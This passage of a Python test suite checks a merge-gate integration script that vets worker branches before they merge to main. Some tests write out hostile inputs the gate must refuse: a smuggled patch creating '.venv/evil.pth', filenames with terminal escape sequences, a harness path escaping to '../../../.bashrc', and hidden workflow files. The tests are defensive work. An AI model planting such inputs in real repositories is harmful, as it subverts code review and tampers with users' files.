    refs = git(lead, env, "--git-dir", str(cand), "for-each-ref", "--format=%(refname)")
    assert "refs/heads/gate/old\n" not in refs + "\n" and "refs/heads/gate/recent" in refs and "gate/old-dated" in refs, refs
    assert "GATE ITSELF CHANGED" not in out and "WARNING" not in out, out
    assert "!!! this candidate changes main's CI steps" in out, out
    assert "  !!! CHANGED RUN STEP (same name, other body): validate.yml: third" in out, out
    sha = git(lead, env, "rev-parse", "main")
    tree = git(lead, env, "rev-parse", "main^{tree}")
    assert len(git(lead, env, "rev-list", "--parents", "-n1", "main").split()) == 3, "a merge commit (--no-ff)"
    assert git(lead, env, "log", "-1", "--format=%s", "main") == "merge: task one"
    assert origin_main() == start, "--no-push pushes nothing"
    stamp = (stamps / f"{sha}.ok").read_text().splitlines()
    assert f"sha={sha}" in stamp and f"tree={tree}" in stamp, stamp
    assert any(line.startswith(f"summary=merge-gate: PASS sha={sha} tree={tree}") for line in stamp), stamp
    assert any(line.startswith(f"checks=merge-gate: CHECKS-PASS sha={sha} tree={tree} secret-scan=clean") for line in stamp), stamp
    assert "changed_step=validate.yml: third" in stamp and "tools=unverified (MERGE_GATE_TOOLS=none)" in stamp, stamp
    assert not list(runs.iterdir()), "the run directories are removed"
    # its worktree is released after a pass (#831, as main did; work package 590's checked removal), recorded so
    assert git(lead, env, "worktree", "list", "--porcelain").count("worktree ") == 1, ("the worktree is released", out)
    assert [line.split("\t")[2] for line in (stamps / "worktrees.tsv").read_text().splitlines()][-2:] == ["integrated", "released"], out
    drop_worktrees(lead, env)
    assert f"refs/heads/gate/{sha}" not in git(lead, env, "--git-dir", str(cand), "for-each-ref"), "its gate ref is removed"
    git(lead, env, "push", "-q", "origin", "main")  # the stamp lets the lead push later through the hook
    before = origin_main()
    assert before == sha

    # Removed steps: refused by main's parser before any unit runs, unless accepted; then stamped.
    no_after = TOY_VALIDATE.format(marks=marks, breaks="third", body='echo changed').replace(
        "      - name: after\n        run: echo after >> \"$MARKS/order\"\n", "")
    worker_branch(lead, env, "task/removed", {"feature-9.txt": "nine\n", ".forgejo/workflows/validate.yml": no_after})
    calls_before = units()
    rc, out = integrate(lead, env, "task/removed")
    nothing_moved(rc, out, "main's parser refuses the candidate's workflows")
    assert "REMOVED RUN STEP (main runs it, the candidate does not): validate.yml: after" in out and units() == calls_before, out
    rc, out = integrate(lead, env, "task/removed", "--accept-removed-steps")
    assert rc == 0, out
    before = origin_main()
    assert "removed_step=validate.yml: after" in (stamps / f"{before}.ok").read_text().splitlines()
    # Moved steps: shown and stamped.
    head, rest = no_after.split("      - name: environment and clean checkout\n")
    env_step, third_step = rest.split("      - name: third\n")
    moved = head + "      - name: third\n" + third_step + "      - name: environment and clean checkout\n" + env_step
    worker_branch(lead, env, "task/moved", {"feature-8.txt": "eight\n", ".forgejo/workflows/validate.yml": moved})
    rc, out = integrate(lead, env, "task/moved")
    assert rc == 0 and "!!! MOVED RUN STEP (another order than main): validate.yml: third" in out, out
    before = origin_main()
    assert any(line.startswith("moved_step=validate.yml: third") for line in (stamps / f"{before}.ok").read_text().splitlines())
    # Added steps: shown and stamped.
    added = moved.replace("      - name: third\n", "      - name: brand new\n        run: echo new\n      - name: third\n", 1)
    worker_branch(lead, env, "task/added", {"feature-7.txt": "seven\n", ".forgejo/workflows/validate.yml": added})
    rc, out = integrate(lead, env, "task/added")
    assert rc == 0 and "!!! ADDED RUN STEP (the candidate runs it, main does not): validate.yml: brand new" in out, out
    before = origin_main()
    assert "added_step=validate.yml: brand new" in (stamps / f"{before}.ok").read_text().splitlines()

    # Stale generated docs: main's harness indexes in the gate; the patch is applied, committed, gated again.
    worker_branch(lead, env, "task/maps", {"feature-2.txt": "two\n",
                                           "tools/agent-harness/harness/MARK": "candidate\n"})
    mode.write_text("maps")
    calls_before = len(gate_calls(tmp))
    rc, out = integrate(lead, env, "task/maps")
    assert rc == 0 and "(attempt 2)" in out, out
    assert {c[5] for c in gate_calls(tmp)[calls_before:]} == {"main"}, "main's harness, not the candidate's"
    merged = origin_main()
    assert git(lead, env, "show", f"{merged}:docs/knowledge-map.md").split() == [
        "feature-0.txt", "feature-1.txt", "feature-2.txt", "feature-7.txt", "feature-8.txt", "feature-9.txt"]
    assert len(git(lead, env, "rev-list", "--parents", "-n1", merged).split()) == 3, "still one merge commit"
    assert re.search(r"^ +docs/knowledge-map.md \| +\d+ \++$", out, re.M), out
    assert any(re.fullmatch(r"maps_patch=docs/knowledge-map.md \| +\d+ \++", line) for line in
               (stamps / f"{merged}.ok").read_text().splitlines()), "and recorded in the stamp"
    assert list(stamps.glob("*.maps.patch")), "the applied patch is kept"
    before = merged
    # Anything but a plain modification of a generated file, or the creation of a generated name, is refused; so is
    # a patch git apply reads differently from the check: a traditional patch smuggled in after a hunk, to a tracked
    # file or to an ignored path.
    rename = "diff --git a/docs/home.md b/docs/km.md\nsimilarity index 100%\nrename from docs/home.md\nrename to docs/km.md\n"
    smuggled = "--- a/shared.txt\n+++ b/shared.txt\n@@ -1 +1 @@\n-one\n+smuggled\n"
    ignored = "--- /dev/null\n+++ b/.venv/evil.pth\n@@ -0,0 +1 @@\n+import os\n"
    for kind, extra, needle in (
            ("maps-mode", None, "not a plain text modification"), ("maps-link", None, "120000"),
            ("maps-delete", None, "not a plain text modification"), ("maps-new", None, "outside the generated names"),
            ("maps-other", None, "shared.txt: not a generated file"), ("maps-extra", rename, "unusable header"),
            ("maps-smuggle", smuggled, "git apply reads other paths in the patch than the check did (docs/knowledge-map.md shared.txt"),
            ("maps-smuggle", ignored, "git apply reads other paths in the patch than the check did (docs/knowledge-map.md .venv/evil.pth")):
        name = f"task/{kind}-{len(extra or '')}"
        worker_branch(lead, env, name, {f"feature-{kind}-{len(extra or '')}.txt": "x\n"})
        mode.write_text(kind)
        if extra:
            (tmp / "extra.patch").write_text(extra)
        rc, out = integrate(lead, env, name)
        nothing_moved(rc, out, needle)
        assert "refused" in out, out
        (tmp / "extra.patch").unlink(missing_ok=True)
        for wt in (lead / ".local/integrate").iterdir():
            assert not (wt / ".venv/evil.pth").exists() and "smuggled" not in (wt / "shared.txt").read_text(), wt
    mode.write_text("pass")
    # A step can write to the unit's output as the gate does: a second result line, or a gate line after the result,
    # refuses the run (the exit code alone decides pass or fail; this keeps forged lines out of the record).
    for kind, needle in (("twopass", "the main gate printed 2 'PASS' lines"),
                         ("afterpass", "the main gate printed 1 gate line(s) after its 'PASS' line"),
                         ("maps-after", "the gate printed 1 gate line(s) after its 'MAPS-STALE' line"),
                         ("checks-twice", "the trusted checks printed 2 'CHECKS-PASS' lines")):
        name = f"task/forged-{kind}"
        worker_branch(lead, env, name, {f"forged-{kind}.txt": "x\n"})
        mode.write_text(kind)
        rc, out = integrate(lead, env, name)
        nothing_moved(rc, out, needle)
    mode.write_text("pass")

    # The candidate touches the gate: refused without --accept-gate-change.
    worker_branch(lead, env, "task/gate", {"scripts/merge-gate.sh": FAKE_GATE.format(gate_id="candidate")})
    rc, out = integrate(lead, env, "task/gate")
    nothing_moved(rc, out, "refused: the candidate touches the gate")
    assert "THE GATE ITSELF CHANGED in this candidate: scripts/merge-gate.sh" in out, out
    runs_on = TOY_VALIDATE.format(marks=marks, breaks="third", body="echo changed").replace(
        "runs-on: homelab-iac", "runs-on: another-runner")
    on_change = TOY_VALIDATE.format(marks=marks, breaks="third", body="echo changed").replace(
        "branches: [main]", "branches: [main, dev]")
    job_env = TOY_VALIDATE.format(marks=marks, breaks="third", body="echo changed").replace(
        "      GREETING: hello\n", "      GREETING: hello\n      MERGE_GATE_NO_LOOPBACK: '1'\n")
    job_if = TOY_VALIDATE.format(marks=marks, breaks="third", body="echo changed").replace(
        "    runs-on: homelab-iac\n", "    runs-on: homelab-iac\n    if: false\n")
    for touched, shown in (({"scripts/install-hooks.sh": "#!/bin/sh\n"}, "scripts/install-hooks.sh"),
                           ({".githooks/pre-push": "#!/bin/sh\nexit 0\n"}, ".githooks/pre-push"),
                           ({"scripts/lead-integrate.sh": "#!/bin/sh\n"}, "scripts/lead-integrate.sh"),
                           ({"Makefile": "install-hooks:\n\ttrue\n"}, "Makefile(install-hooks)"),
                           ({".forgejo/workflows/deploy.yml": "on: workflow_dispatch\njobs: {}\n"}, "deploy.yml"),
                           ({".forgejo/workflows/manual.yml": "on: workflow_dispatch\njobs: {}\n"}, "manual.yml(added)"),
                           ({".forgejo/workflows/validate.yml": runs_on}, "validate.yml(runs-on)"),
                           ({".forgejo/workflows/validate.yml": on_change}, "validate.yml(on)"),
                           ({".forgejo/workflows/validate.yml": job_env}, "validate.yml(job validate env)"),
                           ({".forgejo/workflows/validate.yml": job_if}, "validate.yml(job validate if)"),
                           ({"tests/new.py": "import os\nos.environ.get('MERGE_GATE_NO_LOOPBACK')\n"},
                            "MERGE_GATE_NO_LOOPBACK(tests/new.py)"),
                           ({"harness.yaml": TOY_HARNESS["harness.yaml"] + "verification: {}\n"}, "harness.yaml")):
        name = "task/touch-" + re.sub(r"[^a-z]", "-", next(iter(touched))) + str(len(shown))
        worker_branch(lead, env, name, touched)
        rc, out = integrate(lead, env, name)
        nothing_moved(rc, out, "refused: the candidate touches the gate")
        assert shown in out.split("THE GATE ITSELF CHANGED in this candidate: ")[1].splitlines()[0], (shown, out)
    # Workflows the gate does not run: an unlisted one with any trigger but workflow_dispatch is refused outright.
    for trigger in ("create", "release", "issue_comment", "pull_request_target"):
        name = f"task/unlisted-{trigger.replace('_', '-')}"
        worker_branch(lead, env, name, {f".forgejo/workflows/{trigger}.yml": f"on: {trigger}\njobs: {{}}\n"})
        rc, out = integrate(lead, env, name, "--accept-gate-change")
        nothing_moved(rc, out, "may only have workflow_dispatch")
    # Workflow files Forgejo would read but the gate cannot check: refused outright, before any unit, even accepted.
    for name, files in (("task/wf-subdir", {".forgejo/workflows/nested/evil.yml": "on: push\njobs: {}\n"}),
                        ("task/wf-github", {".github/workflows/evil.yml": "on: push\njobs: {}\n"}),
                        ("task/wf-prefix", {".forgejo/workflows2/evil.yml": "on: push\njobs: {}\n"})):
        worker_branch(lead, env, name, files)
        calls_before = units()
        rc, out = integrate(lead, env, name, "--accept-gate-change")
        nothing_moved(rc, out, "workflow files Forgejo may read that the gate cannot check")
        assert units() == calls_before and next(iter(files)) in out, out
    # An inline gitleaks:allow added by the candidate is a gate change: named, refused without the flag, stamped.
    worker_branch(lead, env, "task/allow", {"notes.txt": "token = abc  # gitleaks:allow\n"})
    rc, out = integrate(lead, env, "task/allow")
    nothing_moved(rc, out, "refused: the candidate touches the gate")
    assert "!!! the candidate adds gitleaks:allow in: notes.txt" in out, out
    worker_branch(lead, env, "task/ignore", {".gitleaksignore": "main-ignore-entry\nanother\n"})
    rc, out = integrate(lead, env, "task/ignore")
    nothing_moved(rc, out, "THE GATE ITSELF CHANGED in this candidate: .gitleaksignore")
    rc, out = integrate(lead, env, "task/allow", "--accept-gate-change")
    assert rc == 0, out
    before = origin_main()
    assert "gitleaks_allow=notes.txt" in (stamps / f"{before}.ok").read_text().splitlines()
    # A false positive of the secret scan: the refusal names the finding by fingerprint; the lead accepts it in the same
    # run only when the candidate's own .gitleaksignore is main's plus exactly the accepted lines.
    mode.write_text("checks-finding")
    git(lead, env, "checkout", "-q", "-b", "task/fp", "origin/main")
    write_files(lead, {"creds.txt": "a line the fake scanner reports\n"})
    finding_commit = commit_all(lead, env, "feat: a false positive")
    fp = f"{finding_commit}:creds.txt:generic-api-key:1"
    (tmp / "finding.fp").write_text(fp)
    git(lead, env, "checkout", "-q", "main")
    rc, out = integrate(lead, env, "task/fp")
    nothing_moved(rc, out, "the trusted checks failed")
    assert f'  fingerprint="{fp}" file="creds.txt" rule="generic-api-key" line=1' in out, out
    assert "re-run with --accept-scan-exception <fingerprint>" in out, out
    git(lead, env, "branch", "-q", "-f", "task/fp-extra", "task/fp")
    for branch, lines in (("task/fp", f"main-ignore-entry\n# 2026-12-05 false positive: a test fixture, reviewed\n{fp}\n"),
                          ("task/fp-extra", f"main-ignore-entry\n{fp}\nsomething-else\n")):
        git(lead, env, "checkout", "-q", branch)
        write_files(lead, {".gitleaksignore": lines})
        commit_all(lead, env, "chore: accept the false positive")
    git(lead, env, "checkout", "-q", "main")
    main_commit = git(lead, env, "rev-parse", "origin/main")
    refusals = [
        (("task/fp", "--accept-scan-exception", "not-a-fingerprint"), "is not a gitleaks fingerprint"),
        (("task/fp", "--accept-scan-exception", fp + "\x1b[2J"), "is not a gitleaks fingerprint"),
        (("task/fp-extra", "--accept-scan-exception", fp), "adds a line that is not an accepted fingerprint: something-else"),
        (("task/fp", "--accept-scan-exception", fp, "--accept-scan-exception", fp.replace(":1", ":2")),
         f"does not add: {fp.replace(':1', ':2')}"),
        (("task/fp", "--accept-scan-exception", "main-ignore-entry"), "is not a gitleaks fingerprint"),
        (("task/fp", f"--accept-scan-exception={main_commit}:x:generic-api-key:1"), f"does not add: {main_commit}:x"),
    ]
    # .gitleaksignore is a regular, non-executable file or nothing, in every run: a link (git shows its target string
    # as its text; it may hold newlines), an executable or a directory is refused, with or without the option. And the
    # exception only adds lines: a changed line of main's is refused.
    def ignore_branch(name, build):
        git(lead, env, "checkout", "-q", "-b", name, finding_commit)
        build(lead / ".gitleaksignore")
        git(lead, env, "add", "-A")
        git(lead, env, "commit", "-q", "-m", f"chore: {name}")
        git(lead, env, "checkout", "-q", "main")

    def link(path):
        path.unlink()
        target = f"main-ignore-entry\n{fp}"
        path.symlink_to(target)
        (lead / target).write_text("main-ignore-entry\ncreds.txt:generic-api-key:1\n")

    def executable(path):
        path.write_text(f"main-ignore-entry\n{fp}\n")
        path.chmod(0o755)

    def directory(path):
        path.unlink()
        path.mkdir()
        (path / "x").write_text(f"main-ignore-entry\n{fp}\n")

    def changed_line(path):
        path.write_text(f"main-ignore-entry-changed\n{fp}\n")
    for name, build in (("task/fp-link", link), ("task/fp-exec", executable), ("task/fp-dir", directory)):
        ignore_branch(name, build)
        for args in (("--accept-scan-exception", fp), ("--accept-gate-change",)):
            calls = units()
            rc, out = integrate(lead, env, name, *args)
            nothing_moved(rc, out, "refused: .gitleaksignore in the candidate is not a regular file (mode 100644)")
            assert units() == calls, "refused before any unit"
    # Comments beside an exception (the repository's convention): `#` in column 1, short, no control character.
    # (A comment accepted: task/fp carries one, see its successful run below.)
    for name, comment, ok in (("task/fp-indented", "  # indented: not a comment by this rule", False),
                              ("task/fp-cr", "# with a carriage return\r", False),
                              ("task/fp-ctrl", "# with an escape \x1b[2J", False),
                              ("task/fp-tab", "# with a\ttab", False),
                              ("task/fp-long", "# " + "x" * 399, False),
                              ("task/fp-fp-cr", fp + "\r", False)):
        ignore_branch(name, lambda path, comment=comment: path.write_bytes(
            f"main-ignore-entry\n{comment}\n{fp}\n".encode("utf-8", "surrogateescape")))
        rc, out = integrate(lead, env, name, "--accept-scan-exception", fp)
        assert not ok
        nothing_moved(rc, out, "refused: --accept-scan-exception needs the candidate's own .gitleaksignore")
    ignore_branch("task/fp-changed", changed_line)
    rc, out = integrate(lead, env, "task/fp-changed", "--accept-scan-exception", fp)
    nothing_moved(rc, out, "the candidate removes or changes lines of main's .gitleaksignore")
    for args, needle in refusals:
        calls = units()
        rc, out = integrate(lead, env, *args)
        nothing_moved(rc, out, needle)
        assert units() == calls, "refused before any unit"
    # The accepted line must name a commit of the candidate, not one of main.
    git(lead, env, "checkout", "-q", "-b", "task/fp-main", "task/fp")
    bad = f"{main_commit}:creds.txt:generic-api-key:1"
    write_files(lead, {".gitleaksignore": f"main-ignore-entry\n{fp}\n{bad}\n"})
    commit_all(lead, env, "chore: and one of main")
    git(lead, env, "checkout", "-q", "main")
    rc, out = integrate(lead, env, "task/fp-main", "--accept-scan-exception", fp, "--accept-scan-exception", bad)
    nothing_moved(rc, out, f"{main_commit} is not a commit of the candidate")
    # The exception exempts only its own lines of .gitleaksignore: with a .gitleaks.toml change, another gate path or an
    # inline gitleaks:allow the candidate still touches the gate: refused without --accept-gate-change, and with it the
    # candidate's gate runs after main's (here it fails, so nothing merges).
    for name, files, named in (("task/fp-toml", {".gitleaks.toml": "[allowlist]\npaths = ['x']\n"}, ".gitleaks.toml"),
                               ("task/fp-hooks", {".githooks/extra": "x\n"}, ".githooks/extra"),
                               ("task/fp-allow", {"notes2.txt": "token # gitleaks:allow\n"}, "gitleaks:allow(notes2.txt)")):
        ignore_branch(name, lambda path, files=files: (path.write_text(f"main-ignore-entry\n{fp}\n"), write_files(lead, files)))
        rc, out = integrate(lead, env, name, "--accept-scan-exception", fp)
        nothing_moved(rc, out, "refused: the candidate touches the gate")
        assert f"THE GATE ITSELF CHANGED in this candidate: {named}" in out and ".gitleaksignore" not in out.split("THE GATE ITSELF CHANGED")[1].splitlines()[0], out
        # The candidate's steps unit runs only when its executor differs from main's (TASK-118 part 2): the branch
        # also changes merge-gate.sh, so that its gate runs (and fails) after main's.
        git(lead, env, "checkout", "-q", name)
        write_files(lead, {"scripts/merge-gate.sh": FAKE_GATE.format(gate_id="candidate")})
        commit_all(lead, env, "feat: the candidate's own gate")
        git(lead, env, "checkout", "-q", "main")
        mode.write_text("passfail")
        (tmp / "passfail.first").unlink(missing_ok=True)
        calls = units()
        rc, out = integrate(lead, env, name, "--accept-scan-exception", fp, "--accept-gate-change")
        nothing_moved(rc, out, "the candidate merge gate failed")
        assert units()[0] == calls[0] + 2, "main's gate, then the candidate's"
        mode.write_text("checks-finding")
    calls = units()
    rc, out = integrate(lead, env, "task/fp", "--accept-scan-exception", fp)
    assert rc == 0, out
    assert f"!!! secret-scan exception accepted for this run and recorded in the stamp: {fp}" in out, out
    assert "THE GATE ITSELF CHANGED" not in out, "the exception alone is not a gate change: no candidate gate run"
    assert units() == (calls[0] + 1, calls[1] + 1), (units(), calls)
    assert (tmp / "checks.ignore").read_text() == f"main-ignore-entry\n{fp}\n", "main's list plus the accepted line"
    stamp = (stamps / f"{origin_main()}.ok").read_text().splitlines()
    assert f"scan_exception={fp}" in stamp and not any(line.startswith("gate_change=") for line in stamp), stamp
    mode.write_text("pass")
    before = origin_main()
    # A test case that skipped itself in the steps unit is counted by the gate and named in the stamp; the stamp
    # also states the network limit.
    mode.write_text("skipcase")
    worker_branch(lead, env, "task/skipcase", {"skipcase.txt": "x\n"})
    rc, out = integrate(lead, env, "task/skipcase")
    assert rc == 0, out
    stamp = (stamps / f"{origin_main()}.ok").read_text().splitlines()
    assert "skipped_case=7 | SKIPPED test_metrics: no loopback in the merge gate's steps unit (CI runs it)" in stamp, stamp
    assert "skipped_case=9 | SKIPPED: the chart rendering (main)" in stamp, stamp
    assert any(line.startswith("skipped_case=and 3 more (in the gate's output, ") for line in stamp), stamp
    assert "lead-integrate: 5 test case(s) skipped themselves in the gate and did not run there" in out, out
    assert "  skipped_case=9 | SKIPPED: the chart rendering (main)" in out, out
    assert f"network_limit={M.EDGE_LIMIT}" in stamp and f"lead-integrate: NOTE {M.EDGE_LIMIT}" in out, out
    # The keyring filter both units ran with (TASK-124): the argv is compared above, the stamp names it.
    assert "syscall_deny=add_key keyctl request_key (EPERM, both units)" in stamp, stamp
    # With a gate change, the candidate's gate's skipped cases are recorded too, under their own key. Its executor
    # changes (a parser comment), so that its steps unit runs (TASK-118 part 2).
    worker_branch(lead, env, "task/skipcase-gate", {".githooks/skip-note": "x\n",
                                                    "scripts/merge-gate-steps.py": STEPS.read_text() + "\n# the candidate's\n"})
    rc, out = integrate(lead, env, "task/skipcase-gate", "--accept-gate-change")
    assert rc == 0, out
    stamp = (stamps / f"{origin_main()}.ok").read_text().splitlines()
    assert "skipped_case=9 | SKIPPED: the chart rendering (main)" in stamp, stamp
    assert "skipped_case_candidate=9 | SKIPPED: the chart rendering (main)" in stamp, stamp
    assert len([line for line in stamp if line.startswith("skipped_case_candidate=")]) == 3, stamp
    assert "lead-integrate: 10 test case(s) skipped themselves" in out, out
    # The names and the count must agree, and the count must be there: otherwise the record could hide what did not run.
    before = origin_main()
    for broken, needle in (("skipoctal", "printed a malformed skipped-more line"),
                           ("skipempty", "printed a malformed skipped-more line"),
                           ("skipzero", "the gate counted 1 skipped test cases but named 0"),
                           ("skipmiscount", "the gate counted 2 skipped test cases but named 1"),
                           ("skipnocount", "has no cases_skipped=")):
        mode.write_text(broken)
        worker_branch(lead, env, f"task/{broken}", {f"{broken}.txt": "x\n"})
        rc, out = integrate(lead, env, f"task/{broken}")
        nothing_moved(rc, out, needle)
    mode.write_text("pass")
    before = origin_main()
    # Candidate-derived names reach the terminal and the stamp without their control characters.
    evil_name = "evil\x1b]0;owned\x07\x1b[2J.yml"
    worker_branch(lead, env, "task/evil-name", {f".forgejo/workflows/{evil_name}": "on: workflow_dispatch\njobs: {}\n"})
    rc, out = integrate(lead, env, "task/evil-name")
    nothing_moved(rc, out, "refused: the candidate touches the gate")
    assert "evil]0;owned[2J.yml(added)" in out and "\x1b" not in out and "\x07" not in out, repr(out)
    rc, out = integrate(lead, env, "task/evil-name", "--accept-gate-change")
    assert rc == 0 and "\x1b" not in out, repr(out)
    before = origin_main()
    stamp_text = (stamps / f"{before}.ok").read_text()
    assert "evil]0;owned[2J.yml(added)" in stamp_text and not re.search(r"[\x00-\x08\x0b-\x1f\x7f]", stamp_text), repr(stamp_text)

    # harness.yaml pointing the harness elsewhere, or gone: named, and refused.
    escape = TOY_HARNESS["harness.yaml"].replace("docs/knowledge-map.md", "../../../.bashrc")
    worker_branch(lead, env, "task/harness-escape", {"harness.yaml": escape})
    rc, out = integrate(lead, env, "task/harness-escape")
    nothing_moved(rc, out, "refused: the candidate touches the gate")
    assert "!!! the candidate's harness.yaml changes where the harness reads and writes: paths" in out, out
    worker_branch(lead, env, "task/harness-gone", {}, remove=("harness.yaml",))
    rc, out = integrate(lead, env, "task/harness-gone")
    nothing_moved(rc, out, "harness.yaml (added or removed)")
    # ... with --accept-gate-change: main's gate, then the candidate's; both pass; both summaries in the stamp.
    calls_before = len(gate_calls(tmp))
    rc, out = integrate(lead, env, "task/gate", "--accept-gate-change")
    assert rc == 0, out
    assert [c[0] for c in gate_calls(tmp)[calls_before:]] == ["main", "candidate"], gate_calls(tmp)
    merged = origin_main()
    stamp = (stamps / f"{merged}.ok").read_text()
    assert f"summary_candidate_gate=merge-gate: PASS sha={merged} " in stamp and "gate_change=scripts/merge-gate.sh" in stamp
    before = merged
    # ... and when the candidate's gate fails, nothing moves even though main's passed.
    worker_branch(lead, env, "task/gate-fails", {"scripts/merge-gate.sh": "#!/usr/bin/env bash\nexit 1\n"})
    rc, out = integrate(lead, env, "task/gate-fails", "--accept-gate-change")
    nothing_moved(rc, out, "the candidate merge gate failed")
    # ... and a candidate that deletes the gate is refused.
    worker_branch(lead, env, "task/no-gate", {}, remove=("scripts/merge-gate.sh",))
    rc, out = integrate(lead, env, "task/no-gate", "--accept-gate-change")
    nothing_moved(rc, out, "the candidate removes the merge gate")

    # A conflict stops before the gate; the worktree is left for the lead.
    worker_branch(lead, env, "task/conflict", {"shared.txt": "worker\n"})
    other = tmp / "other"
    git(tmp, env, "clone", "-q", str(origin), str(other))
    (other / "shared.txt").write_text("lead\n")
    racing = commit_all(other, env, "toy: someone else's change on main")
    git(other, env, "push", "-q", "--no-verify", "origin", "main")
    calls = units()
    rc, out = integrate(lead, env, "task/conflict")
    assert rc != 0 and "merge conflict" in out, out
    assert git(lead, env, "rev-parse", "main") == before and origin_main() == racing
    assert units() == calls, "no gate run after a conflict"
    left = [p for p in (lead / ".local/integrate").iterdir() if p.name.startswith("task-conflict-")]
    assert len(left) == 1 and (left[0] / "shared.txt").read_text().startswith("<<<<<<<"), "worktree left for the lead"


def check_integration_bootstrap(tmp: Path):
    """origin/main has no gate yet: refused before any file of the candidate is parsed; with the flag the
    candidate's gate runs, with a warning, and the stamp says so."""
    env, origin, lead = setup_integration(tmp, {})
    marker = tmp / "candidate-parser-ran"
    parser = STEPS.read_text().replace("\nimport argparse\n", f"\nimport argparse\nopen({str(marker)!r}, 'w').close()\n", 1)
    worker_branch(lead, env, "task/introduce", fake_gate_files("introduced") | {"scripts/merge-gate-steps.py": parser})
    rc, out = integrate(lead, env, "task/introduce")
    assert rc != 0 and "has no merge gate yet (bootstrap)" in out and "--accept-gate-change" in out, out
    assert not marker.exists(), "the candidate's parser ran before the refusal"
    assert not (tmp / "systemd-run.argv").exists()
    drop_worktrees(lead, env)
    rc, out = integrate(lead, env, "task/introduce", "--accept-gate-change")
    assert rc == 0, out
    assert marker.exists() and "WARNING: origin/main has no merge gate yet (bootstrap)" in out, out
    assert [c[0] for c in gate_calls(tmp)] == ["introduced"], gate_calls(tmp)
    sha = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    assert "gate=bootstrap" in (lead / f".local/merge-gate/{sha}.ok").read_text()


def check_integration_self_rewrite(tmp: Path):
    """lead-integrate.sh fast-forwards the checkout it is read from: a rewrite of the running script, in place and
    longer than the original, while its units run, changes nothing about the integration in progress."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    driver = tmp / "driver/lead-integrate.sh"
    driver.parent.mkdir()
    shutil.copy(INTEGRATE, driver)
    shutil.copy(ROOT / "scripts/lead-worktrees.sh", driver.parent)  # sourced from beside the script (work package 590)
    junk = Path(f"{driver}.junk")
    junk.write_text("echo REWRITTEN-DRIVER-RAN >&2; exit 7\n" * 4000)
    assert junk.stat().st_size > driver.stat().st_size
    env["REWRITE_DRIVER"] = str(driver)
    worker_branch(lead, env, "task/rewrite", {"feature-r.txt": "r\n"})
    result = run(["bash", str(driver), "task/rewrite"], lead, env, check=False, stdin="")
    out = result.stdout + result.stderr
    assert driver.read_text() == junk.read_text(), "the stub rewrote the running driver"
    assert result.returncode == 0 and "REWRITTEN-DRIVER-RAN" not in out, out
    sha = git(lead, env, "--git-dir", str(origin), "rev-parse", "main")
    assert (lead / f".local/merge-gate/{sha}.ok").is_file() and "pushed main" in out, out
    # The structure that makes it so: one function, called with the exit on the last line.
    lines = INTEGRATE.read_text().rstrip("\n").splitlines()
    assert lines[-1] == 'main "$@"; exit $?' and lines[-2] == "}" and "\nmain() {\n" in INTEGRATE.read_text(), lines[-3:]


def check_integration_gate_account(tmp: Path):
    """The gate account as on the host, where the tests' account stands in for it: its run directories are closed to
    the lead (only sudo gets in), its home is mounted over only when it is a plain directory (a NOTE otherwise), and
    without a passwd entry the run stops with a message before anything happens."""
    env, origin, lead = setup_integration(tmp, fake_gate_files("main"))
    stamps = lead / ".local/merge-gate"

    def origin_main():
        return git(lead, env, "--git-dir", str(origin), "rev-parse", "main")

    # Run directories the caller cannot enter: everything the lead does inside one goes through sudo.
    locked = tmp / "sudo.locked"
    worker_branch(lead, env, "task/locked", {"locked.txt": "x\n"})
    rc, out = integrate(lead, env | {"SUDO_LOCKED": str(locked)}, "task/locked")
    assert rc == 0, out
    assert len(locked.read_text().split()) == 2, "both units' run directories were closed to the caller"
    check_unit_argv(tmp, env, git(lead, env, "rev-parse", "main~1"))
    # A home that is not an existing plain directory: no mount, and a NOTE in the output and the log.
    (tmp / "home-file").write_text("")
    (tmp / "home-link").symlink_to(tmp / "gate-home")
    for home in (tmp / "home-file", tmp / "home-link", tmp / "no-such-home", "/home/with space", "relative/home"):
        (tmp / "getent.home").write_text(str(home))
        start = origin_main()
        worker_branch(lead, env, f"task/home-{len(str(home))}-{Path(str(home)).name.replace(' ', '-')}", {"home.txt": f"{home}\n"})
        rc, out = integrate(lead, env, f"task/home-{len(str(home))}-{Path(str(home)).name.replace(' ', '-')}")
        assert rc == 0, out
        note = f"lead-integrate: NOTE the home of {env['MERGE_GATE_USER']} ('{home}') is not an existing plain directory: nothing is mounted over it"
        assert out.count(note) == 2 and note in (stamps / f"{origin_main()}.log").read_text(), out
        check_unit_argv(tmp, env, start, home=None)
    # PrivatePIDs= from the service manager's version (the client's, 999 here, is not asked): below 257 or unreadable
    # the run is refused, unless the lead allows it, and then the output and the stamp say so.
    (tmp / "getent.home").write_text(str(tmp / "gate-home"))
    for version, allow, outcome in (("259", False, "pids"), ("257", False, "pids"), ("256", False, "refused"),
                                    ("unreadable", False, "refused"), ("garbage", False, "refused"),
                                    ("256", True, "without"), ("unreadable", True, "without")):
        start = origin_main()
        name = f"task/systemd-{version}-{int(allow)}"
        worker_branch(lead, env, name, {"systemd.txt": f"{version} {allow}\n"})
        run_env = env | {"SYSTEMD_VERSION": version} | ({"MERGE_GATE_ALLOW_NO_PRIVATE_PIDS": "1"} if allow else {})
        rc, out = integrate(lead, run_env, name)
        shown = "unreadable" if version in ("unreadable", "garbage") else version
        if outcome == "refused":
            assert rc != 0 and f"the service manager reports version '{shown}': the units run without PrivatePIDs=" in out, out
            assert "refusing to gate (MERGE_GATE_ALLOW_NO_PRIVATE_PIDS=1" in out and origin_main() == start, out
            drop_worktrees(lead, env)
            continue
        assert rc == 0, out
        stamp = (stamps / f"{origin_main()}.ok").read_text()
        without = outcome == "without"
        assert ("without PrivatePIDs=" in out) == without and ("private_pids=no" in stamp) == without, out
        check_unit_argv(tmp, env, start, no_pid_namespace=without)
    # Never as root.
    (tmp / "id.root").write_text("")
    rc, out = integrate(lead, env, "task/nouser")
    assert rc != 0 and "refusing to run as root" in out, out
    (tmp / "id.root").unlink()
    # core.hooksPath in any scope refuses the run (the push would run hooks from elsewhere than .git/hooks).
    for scope in ([], ["--global"]):
        git(lead, env, "config", *scope, "core.hooksPath", ".githooks")
        start = origin_main()
        rc, out = integrate(lead, env, "task/nouser")
        assert rc != 0 and "core.hooksPath is set for the lead (.githooks)" in out and origin_main() == start, out
        git(lead, env, "config", *scope, "--unset", "core.hooksPath")
    # No passwd entry: a message, not a silent end under set -e.
    (tmp / "getent.nouser").write_text("")
    worker_branch(lead, env, "task/nouser", {"nouser.txt": "x\n"})
    start = origin_main()
